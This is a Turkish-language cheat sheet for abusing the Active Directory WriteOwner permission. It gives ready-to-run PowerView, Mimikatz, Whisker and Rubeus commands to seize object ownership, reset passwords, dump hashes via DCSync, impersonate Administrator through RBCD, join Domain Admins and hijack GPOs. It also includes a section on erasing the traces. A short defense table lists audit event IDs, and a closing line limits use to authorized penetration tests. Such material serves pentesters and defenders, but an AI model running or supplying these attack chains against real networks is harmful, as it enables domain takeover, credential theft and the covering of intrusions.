# 🔐 Active Directory — WriteOwner ACL Cheat Sheet

> **WriteOwner** yetkisi — bir kullanıcıya AD nesnesinin **sahibini değiştirme** izni verir.  
> Sahibi değiştirdikten sonra **WriteDACL** yetkisi elde etmek ve tam kontrolü ele geçirmek mümkündür.

---

## 📌 Keşif (Enumeration)

### Tüm WriteOwner Yetkilerini Bulma
```powershell
Get-DomainObjectAcl | Where-Object {$_.ActiveDirectoryRights -eq "WriteOwner"} |
  Select-Object @{Name="PrincipalName"; Expression={Convert-SidToName $_.SecurityIdentifier}},
                @{Name="ObjectSid"; Expression={Convert-SidToName $_.ObjectSid}},
                ActiveDirectoryRights -Unique
```

### Belirli Bir Nesnede WriteOwner Arama
```powershell
Get-DomainObjectAcl -Identity "jkimmich" |
  Where-Object {$_.ActiveDirectoryRights -eq "WriteOwner"} |
  Select-Object @{Name="PrincipalName"; Expression={Convert-SidToName $_.SecurityIdentifier}},
                ActiveDirectoryRights -Unique
```

### Belirli Bir Kullanıcının Hangi Nesneler Üzerinde WriteOwner Yetkisine Sahip Olduğunu Bulma
```powershell
$sid = Convert-NameToSid "targetuser"
Get-DomainObjectAcl | Where-Object {
    $_.ActiveDirectoryRights -match "WriteOwner" -and
    $_.SecurityIdentifier -eq $sid
} | Select-Object ObjectDN, ActiveDirectoryRights
```

### BloodHound ile Görselleştirme
```
BloodHound → Node Search → jkimmich → Outbound Object Control → WriteOwner
```

---

## ⚔️ İstismar (Exploitation)

### Aşama 1 — Nesnenin Sahibini Kendinize Değiştirin

```powershell
# PowerView ile
Set-DomainObjectOwner -Identity "jkimmich" -OwnerIdentity "attacker_user"
```

```powershell
# PowerShell ile (manuel)
$acl = Get-Acl "AD:\CN=jkimmich,DC=domain,DC=local"
$acl.SetOwner([System.Security.Principal.NTAccount]"DOMAIN\attacker_user")
Set-Acl "AD:\CN=jkimmich,DC=domain,DC=local" $acl
```

---

### Aşama 2 — WriteDACL Yetkisi Ekleyin

```powershell
# Sahibi değiştirdikten sonra WriteDACL yetkisi verin
Add-DomainObjectAcl -TargetIdentity "jkimmich" `
                    -PrincipalIdentity "attacker_user" `
                    -Rights WriteDACL
```

---

### Aşama 3 — Hedefe Göre Saldırı

#### 🧑 Hedef: Kullanıcı (User Object)

**A) Parolayı Sıfırlama (ForceChangePassword)**
```powershell
Add-DomainObjectAcl -TargetIdentity "jkimmich" `
                    -PrincipalIdentity "attacker_user" `
                    -Rights ResetPassword

$cred = ConvertTo-SecureString "NewP@ss123!" -AsPlainText -Force
Set-DomainUserPassword -Identity "jkimmich" -AccountPassword $cred
```

**B) Hash Alma (DCSync — Domain Admin Gerektirir)**
```powershell
Add-DomainObjectAcl -TargetIdentity "DC=domain,DC=local" `
                    -PrincipalIdentity "attacker_user" `
                    -Rights DCSync

# Mimikatz ile
lsadump::dcsync /domain:domain.local /user:jkimmich
```

**C) Shadow Credentials (ADCS Olmasa da Çalışır)**
```powershell
# Whisker ile
Whisker.exe add /target:jkimmich

# Sonrasında Rubeus ile TGT al
Rubeus.exe asktgt /user:jkimmich /certificate:<base64> /password:<pass> /ptt
```

---

#### 🖥️ Hedef: Bilgisayar (Computer Object)

**Resource-Based Constrained Delegation (RBCD) Saldırısı**
```powershell
# Bilgisayarın sahibini değiştirin
Set-DomainObjectOwner -Identity "TARGETPC$" -OwnerIdentity "attacker_user"

# WriteDACL ekleyin
Add-DomainObjectAcl -TargetIdentity "TARGETPC$" `
                    -PrincipalIdentity "attacker_user" `
                    -Rights WriteDACL

# Sahte bilgisayar hesabı oluşturun
New-MachineAccount -MachineAccount "FakePC" -Password (ConvertTo-SecureString "P@ss123!" -AsPlainText -Force)

# RBCD yapılandırın
$fakeSID = Get-DomainComputer "FakePC" -Properties objectsid | Select -Expand objectsid
$SD = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$fakeSID)"
$SDBytes = New-Object byte[] ($SD.BinaryLength)
$SD.GetBinaryForm($SDBytes, 0)
Set-DomainObject -Identity "TARGETPC$" -Set @{'msds-allowedtoactonbehalfofotheridentity'=$SDBytes}

# S4U2Self/S4U2Proxy ile kimlik taklidi (impersonation)
Rubeus.exe s4u /user:FakePC$ /rc4:<NTLM> /impersonateuser:Administrator /msdsspn:cifs/TARGETPC.domain.local /ptt
```

---

#### 🏢 Hedef: Grup (Group Object)

**Kendinizi Gruba Ekleme**
```powershell
Set-DomainObjectOwner -Identity "Domain Admins" -OwnerIdentity "attacker_user"

Add-DomainObjectAcl -TargetIdentity "Domain Admins" `
                    -PrincipalIdentity "attacker_user" `
                    -Rights WriteMembers

Add-DomainGroupMember -Identity "Domain Admins" -Members "attacker_user"
```

---

#### 🌐 Hedef: GPO (Group Policy Object)

```powershell
Set-DomainObjectOwner -Identity "<GPO-GUID>" -OwnerIdentity "attacker_user"

Add-DomainObjectAcl -TargetIdentity "<GPO-GUID>" `
                    -PrincipalIdentity "attacker_user" `
                    -Rights All

# GPO ile her şey: komut çalıştırma, yerel yönetici ekleme, zamanlanmış görev (scheduled task)
```

---

## 🔄 Tam Saldırı Zinciri (Attack Chain)

```
WriteOwner yetkisi
    │
    ▼
Set-DomainObjectOwner  ──►  Sahibi değiştir
    │
    ▼
Add-DomainObjectAcl    ──►  WriteDACL / GenericAll elde et
    │
    ├──► Kullanıcı hedefi  → ForceChangePassword / Shadow Credentials / DCSync
    ├──► Grup hedefi       → WriteMembers → gruba eklen
    ├──► Bilgisayar hedefi → RBCD → S4U2Proxy → Impersonation
    └──► GPO hedefi        → Zararlı GPO → RCE / Kalıcılık (Persistence)
```

---

## 🧹 İzleri Silme (Cleanup)

```powershell
# ACL'yi geri alma
Remove-DomainObjectAcl -TargetIdentity "jkimmich" `
                       -PrincipalIdentity "attacker_user" `
                       -Rights WriteDACL

# Sahibi geri alma
Set-DomainObjectOwner -Identity "jkimmich" -OwnerIdentity "Domain Admins"
```

---

## 🛡️ Savunma (Defense)

| Kontrol | Açıklama |
|--------|----------|
| **Privileged Access Workstation** | Yönetici işlemlerini izole etmek |
| **Protected Users Grubu** | Hassas hesapları korumak |
| **AdminSDHolder izleme** | Korunan nesnelerdeki ACL değişikliklerini takip etmek |
| **AD Denetimi (Auditing)** | `4662` — Nesne erişimi, `5136` — Dizin nesnesi değişikliği |
| **BloodHound/PlumHound** | WriteOwner yollarını düzenli olarak denetlemek |
| **Tiered Admin Modeli** | T0/T1/T2 ayrımı ile yanal hareketi (lateral movement) sınırlandırmak |

### İzleme İçin Event ID'ler
```
4662 → AD nesnesine erişim (WriteOwner kullanımı)
5136 → AD nesnesinin değiştirilmesi (sahip değişikliği)
4670 → Nesnenin izinlerinin değiştirilmesi
```

---

## 🔧 Kullanılan Araçlar

| Araç | İşlev |
|------|----------|
| `PowerView` | Keşif, ACL değişikliği |
| `BloodHound` | Saldırı yolu görselleştirme |
| `Whisker` | Shadow Credentials |
| `Rubeus` | Kerberos TGT/S4U |
| `Mimikatz` | DCSync, Pass-the-Hash |
| `Impacket` | Linux üzerinden DCSync (`secretsdump.py`) |

---

*Bu cheat sheet yalnızca yetkili sızma testi ortamlarında kullanılmak üzere hazırlanmıştır.*
